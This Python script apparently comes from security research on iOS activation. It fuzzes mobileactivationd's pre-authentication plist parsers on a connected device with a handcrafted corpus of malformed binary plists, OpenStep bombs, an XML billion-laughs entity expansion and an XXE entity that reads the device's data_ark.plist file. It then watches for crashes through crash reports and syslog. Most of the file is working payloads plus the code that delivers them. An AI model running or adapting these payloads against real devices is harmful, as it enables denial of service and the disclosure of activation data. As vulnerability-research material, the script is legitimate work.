"""Pathological CFPropertyList corpus against mobileactivationd's two pre-auth parsers.

Route A  HandleActivationInfoWithSessionRequest  Value = bytes (parsed as a plist)
Route B  HandleActivationInfoRequest             AccountToken = bytes (parsed by
         extract_account_token before the signature gate)

Cases are handcrafted binary plists (cycles, depth bombs, count/offset lies,
lying trailers, huge length fields), OpenStep ASCII bombs, and XML entity/depth
constructs. Each case gets a liveness check; the crash-report directory is
diffed before/after; syslog is scanned for the daemon's own fault lines.

Non-destructive: no AFC writes, no state-changing commands.

Evidence:
    lab/snapshots/ma-parser-corpus-<stamp>.json
    lab/logs/ma-parser-corpus-<stamp>.jsonl
"""
from __future__ import annotations

import asyncio
import json
import pathlib
import plistlib
import struct
import sys
import time

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
import _common as C  # noqa: E402

NOTES = C.ROOT / "ios-activation-protocol-notes-main" / "ios-activation-protocol-notes-main" / "scripts"
sys.path.insert(0, str(NOTES / "lib"))
import activation as act  # noqa: E402

from pymobiledevice3.services.crash_reports import CrashReportsManager  # noqa: E402
from pymobiledevice3.services.syslog import SyslogService  # noqa: E402

from cryptography.hazmat.primitives import hashes  # noqa: E402
from cryptography.hazmat.primitives.asymmetric import padding  # noqa: E402

CRASH = ("Terminating app due to uncaught exception", "NSInvalidArgumentException",
         "EXC_BAD_ACCESS", "EXC_CRASH", "SIGABRT", "SIGSEGV", "SIGBUS", "SIGILL",
         "Saved type", "panic", "Jetsam", "mobileactivationd")


# ---------------------------------------------------------------- bplist craft

def bplist(objects: list[bytes], top: int = 0, ref_size: int = 1,
           offset_table: bytes | None = None, off_size: int | None = None,
           num_objects: int | None = None, ot_offset: int | None = None) -> bytes:
    body = bytearray(b"bplist00")
    offsets = []
    for obj in objects:
        offsets.append(len(body))
        body += obj
    if offset_table is None:
        if off_size is None:
            off_size = max(1, (max(offsets or [0]).bit_length() + 7) // 8)
        offset_table = b"".join(o.to_bytes(off_size, "big") for o in offsets)
    if off_size is None:
        off_size = 1
    body += offset_table
    actual_ot = ot_offset if ot_offset is not None else len(body) - len(offset_table)
    n = num_objects if num_objects is not None else len(objects)
    body += b"\x00" * 6
    body += bytes([off_size, ref_size])
    body += struct.pack(">QQQ", n, top, actual_ot)
    return bytes(body)


def arr(refs: bytes, count: int | None = None) -> bytes:
    n = len(refs) if count is None else count
    if n < 15:
        return bytes([0xA0 | n]) + refs
    return b"\xAF" + int_obj(n) + refs


def dict_obj(krefs: bytes, vrefs: bytes, count: int | None = None) -> bytes:
    n = len(krefs) if count is None else count
    if n < 15:
        return bytes([0xD0 | n]) + krefs + vrefs
    return b"\xDF" + int_obj(n) + krefs + vrefs


def int_obj(v: int) -> bytes:
    for size, code in ((1, 0x10), (2, 0x11), (4, 0x12), (8, 0x13)):
        if v < (1 << (8 * size)):
            return bytes([code]) + v.to_bytes(size, "big")
    raise ValueError(v)


def r(idx: int, size: int = 1) -> bytes:
    return idx.to_bytes(size, "big")


def deep_arrays(depth: int) -> bytes:
    ref = max(1, (depth.bit_length() + 7) // 8)
    objs = [b"\xA1" + r(i + 1, ref) for i in range(depth)]
    objs.append(b"\x09")
    return bplist(objs, top=0, ref_size=ref)


def cycle_array() -> bytes:
    return bplist([b"\xA1\x00"], top=0, ref_size=1)


def cycle_dict() -> bytes:
    return bplist([dict_obj(r(1), r(0)), b"\x51a"], top=0, ref_size=1)


def valid_dict() -> bytes:
    return bplist([dict_obj(r(1), r(2)), b"\x51a", b"\x51b"], top=0, ref_size=1)


def cases() -> list[tuple[str, bytes]]:
    vd = valid_dict()
    out: list[tuple[str, bytes]] = [
        ("bp-cycle-array", cycle_array()),
        ("bp-cycle-dict", cycle_dict()),
        ("bp-deep-4096", deep_arrays(4096)),
        ("bp-deep-65536", deep_arrays(65536)),
        ("bp-huge-array-count", bplist([b"\xAF" + int_obj(0x7FFFFFFF)], top=0, ref_size=1)),
        ("bp-huge-dict-count", bplist([b"\xDF" + int_obj(0x7FFFFFFF)], top=0, ref_size=1)),
        ("bp-huge-string-len", bplist([b"\x5F" + int_obj(0x7FFFFFFF)], top=0, ref_size=1)),
        ("bp-huge-data-len", bplist([b"\x4F" + int_obj(0x01000000)], top=0, ref_size=1)),
        ("bp-bad-offset", bplist([b"\x51a"], top=0, ref_size=1, offset_table=b"\xFF")),
        ("bp-offset-table-oob", bplist([b"\x51a"], top=0, ref_size=1, ot_offset=0xFFFF)),
        ("bp-numobjects-lie", bplist([b"\x51a"], top=0, ref_size=1, num_objects=0x7FFFFFFF)),
        ("bp-refsize8", bplist([dict_obj(r(1, 8), r(2, 8)), b"\x51a", b"\x51b"], top=0, ref_size=8)),
        ("bp-trailer-only", b"bplist00" + b"\x00" * 6 + b"\x01\x01" + struct.pack(">QQQ", 0, 0, 0)),
        ("bp-header-only", b"bplist00"),
        ("bp-trunc-7", vd[:-7]),
        ("bp-trunc-half", vd[: len(vd) // 2]),
        ("bplist16-bad", b"bplist16" + bytes(range(64))),
        ("bp-uid-huge", bplist([b"\x80" + b"\xFF" * 8], top=0, ref_size=1)),
        ("bp-utf16-odd", bplist([b"\x6F" + int_obj(15) + b"A" * 15], top=0, ref_size=1)),
        ("Os-deep-array-64k", b"(" * 65536 + b"1" + b")" * 65536),
        ("os-deep-dict-32k", b"{a=" * 32768 + b"1" + b";}" * 32768),
        ("os-unterminated-quote", b'"' + b"A" * 200000),
        ("os-huge-data", b"<" + b"00" * 200000),
        ("os-odd-data", b"<0011223>"),
        ("os-bad-escape", b'"\\U00ZZ\\U"'),
        ("os-comment-bomb", b"//" + b"A" * 200000 + b"\n{}"),
        ("os-brace-bomb", b"}" * 200000),
        ("os-eq-bomb", b"=" * 200000),
        ("os-nul-mid", b"{a=" + b"\x00" * 1000 + b";}"),
        ("os-semicolon-chain", b"{" + b"a=1;" * 10000 + b"}"),
        ("xml-billion-laughs", (
            b'<?xml version="1.0"?><!DOCTYPE plist ['
            + b"".join(b'<!ENTITY l%d "%s">' % (i, (b"&l%d;" % (i - 1)) * 10) for i in range(1, 10))
            + b'<!ENTITY l0 "aaaaaaaaaa">'
            + b']><plist version="1.0"><dict><key>k</key><string>&l9;</string></dict></plist>')),
        ("xml-deep-array-8192", (
            b'<?xml version="1.0"?><plist version="1.0">'
            + b"<array>" * 8192 + b"<string>x</string>" + b"</array>" * 8192 + b"</plist>")),
        ("xml-xxe-data-ark", (
            b'<?xml version="1.0"?><!DOCTYPE plist [<!ENTITY xxe SYSTEM '
            b'"file:///private/var/mobile/Library/mad/data_ark.plist">]>'
            b'<plist version="1.0"><dict><key>k</key><string>&xxe;</string></dict></plist>')),
        ("xml-marker-echo", b'<?xml version="1.0"?><plist version="1.0"><dict><key>MARKER_ABC</key></dict></plist>'),
        ("xml-huge-key", b"<plist version=\"1.0\"><dict><key>" + b"A" * 100000
                         + b"</key><string>x</string></dict></plist>"),
        ("xml-nul", b"<?xml version='1.0'?><plist>\x00</plist>"),
    ]
    return out


# ------------------------------------------------------------------ harness

async def crash_list(ld) -> list[str]:
    try:
        async with CrashReportsManager(ld) as mgr:
            return list(await mgr.ls("/", depth=1))
    except Exception:  # noqa: BLE001
        return []


async def alive(ld) -> tuple[bool, str]:
    for attempt in (1, 2):
        try:
            res = await asyncio.wait_for(act.command(ld, "GetActivationStateRequest"), timeout=6)
            return ("Error" not in res, str(res.get("Value", res))[:80])
        except Exception as exc:  # noqa: BLE001
            if attempt == 2:
                return (False, f"{type(exc).__name__}: {exc}")
            await asyncio.sleep(2.0)
    return (False, "unreachable")


async def main() -> int:
    C.ensure_dirs()
    ld = await act.connect()
    stamp = C.stamp()
    snap: dict = {"started": C.now_iso(), "route_a": [], "route_b": []}
    lines: list[dict] = []
    stop = asyncio.Event()

    async def reader() -> None:
        try:
            async with SyslogService(ld) as svc:
                async for line in svc.watch():
                    text = str(line)
                    if any(m.lower() in text.lower() for m in CRASH):
                        lines.append({"t": round(time.time(), 3), "line": text[:1800]})
                    if stop.is_set():
                        break
        except Exception as exc:  # noqa: BLE001
            lines.append({"t": round(time.time(), 3), "line": f"<syslog {type(exc).__name__}: {exc}>"})

    task = asyncio.create_task(reader())
    await asyncio.sleep(1.2)

    try:
        snap["crashes_before"] = await crash_list(ld)
        corpus = cases()
        print(f"[*] corpus: {len(corpus)} cases; crashes before: {len(snap['crashes_before'])}")

        # Route A: Value wrapper parser, no session needed.
        for label, payload in corpus:
            mark = len(lines)
            t0 = time.monotonic()
            try:
                result = await asyncio.wait_for(
                    act.send(ld, {"Command": "HandleActivationInfoWithSessionRequest", "Value": payload}),
                    timeout=15)
                row = {"label": label, "bytes": len(payload),
                       "ms": int((time.monotonic() - t0) * 1000),
                       "innermost": act.innermost(result)[:300],
                       "raw": str(result.get("Error", ""))[:700]}
            except asyncio.TimeoutError:
                row = {"label": label, "bytes": len(payload),
                       "ms": int((time.monotonic() - t0) * 1000), "timeout": True}
            except Exception as exc:  # noqa: BLE001
                row = {"label": label, "bytes": len(payload),
                       "ms": int((time.monotonic() - t0) * 1000),
                       "exception": f"{type(exc).__name__}: {exc}"}
            await asyncio.sleep(0.3)
            row["log"] = [e["line"][:250] for e in lines[mark:]][-4:]
            row["alive"], row["state"] = await alive(ld)
            snap["route_a"].append(row)
            flag = "!!" if (row.get("timeout") or not row["alive"] or
                            any("Saved type" in l for l in row["log"])) else "  "
            print(f"{flag}A {label:<26} {row.get('ms',0):>5}ms {row.get('innermost','')[:70]:<70} alive={row['alive']}")
            if not row["alive"]:
                print("[!] daemon unresponsive after case; pausing 10s")
                await asyncio.sleep(10)
                row["alive_retry"], _ = await alive(ld)

        # Route B: AccountToken parser, one fresh session per case, subset.
        subset = {"bp-cycle-array", "bp-deep-4096", "bp-deep-65536", "bp-huge-array-count",
                  "bp-numobjects-lie", "bp-offset-table-oob", "bp-utf16-odd",
                  "Os-deep-array-64k", "os-deep-dict-32k", "os-unterminated-quote",
                  "os-huge-data", "xml-xxe-data-ark", "xml-deep-array-8192",
                  "xml-billion-laughs", "xml-marker-echo"}
        key, cert = act.rsa_key_and_cert()
        for label, payload in corpus:
            if label not in subset:
                continue
            try:
                session = await asyncio.wait_for(act.open_session(ld, post_activation=False), timeout=90)
            except Exception as exc:  # noqa: BLE001
                snap["route_b"].append({"label": label, "session_error": f"{type(exc).__name__}: {exc}"})
                print(f"  B {label:<26} session error")
                continue
            if session is None:
                snap["route_b"].append({"label": label, "session_error": "none"})
                continue
            serial = session.inner.get("DeviceID", {}).get("SerialNumber")
            bb = session.inner.get("BasebandRequestInfo") or {}
            extra = {k: bb[k] for k in ("InternationalMobileEquipmentIdentity",
                                        "InternationalMobileEquipmentIdentity2",
                                        "MobileEquipmentIdentifier") if bb.get(k)}
            ident = {"SerialNumber": serial, "UniqueDeviceID": ld.udid,
                     "ActivationRandomness": act.randomness_of(session), **extra}
            record = {
                "AccountToken": payload,
                "AccountTokenXML": plistlib.dumps(ident, fmt=plistlib.FMT_XML),
                "AccountTokenSignature": key.sign(payload, padding.PKCS1v15(), hashes.SHA256()),
                "DeviceCertificate": cert,
                "SerialNumber": serial,
                "UniqueDeviceID": ld.udid,
                "LDActivationVersion": 2,
                "ActivationRandomness": act.randomness_of(session),
            }
            mark = len(lines)
            t0 = time.monotonic()
            try:
                result = await asyncio.wait_for(
                    act.send(ld, {"Command": "HandleActivationInfoRequest", "Value": record}), timeout=25)
                row = {"label": label, "bytes": len(payload),
                       "ms": int((time.monotonic() - t0) * 1000),
                       "innermost": act.innermost(result)[:300],
                       "raw": str(result.get("Error", ""))[:700]}
            except asyncio.TimeoutError:
                row = {"label": label, "timeout": True,
                       "ms": int((time.monotonic() - t0) * 1000)}
            except Exception as exc:  # noqa: BLE001
                row = {"label": label, "exception": f"{type(exc).__name__}: {exc}",
                       "ms": int((time.monotonic() - t0) * 1000)}
            await asyncio.sleep(0.4)
            row["log"] = [e["line"][:250] for e in lines[mark:]][-4:]
            row["alive"], row["state"] = await alive(ld)
            snap["route_b"].append(row)
            print(f"  B {label:<26} {row.get('ms',0):>5}ms {str(row.get('innermost',''))[:70]:<70} alive={row['alive']}")
            if not row["alive"]:
                print("[!] daemon unresponsive after case; pausing 10s")
                await asyncio.sleep(10)
                row["alive_retry"], _ = await alive(ld)

        snap["crashes_after"] = await crash_list(ld)
        snap["new_crashes"] = [x for x in snap["crashes_after"] if x not in snap["crashes_before"]]
        snap["state_after"] = {k: await ld.get_value(key=k) for k in ("ActivationState", "BrickState")}
        print(f"[*] new crashes: {snap['new_crashes']}")
        print(f"[*] state: {snap['state_after']}")
    finally:
        stop.set()
        task.cancel()
        try:
            await task
        except asyncio.CancelledError:
            pass
        try:
            await ld.close()
        except Exception:  # noqa: BLE001
            pass

    logp = C.LOGS / f"ma-parser-corpus-{stamp}.jsonl"
    logp.write_text("\n".join(json.dumps(e, ensure_ascii=False) for e in lines), encoding="utf-8")
    out = C.SNAPSHOTS / f"ma-parser-corpus-{stamp}.json"
    out.write_text(json.dumps(snap, indent=2, default=str), encoding="utf-8")
    print(f"[*] logs: {logp}")
    print(f"[*] evidence: {out}")
    return 0


if __name__ == "__main__":
    C.setup_console()
    raise SystemExit(asyncio.run(main()))
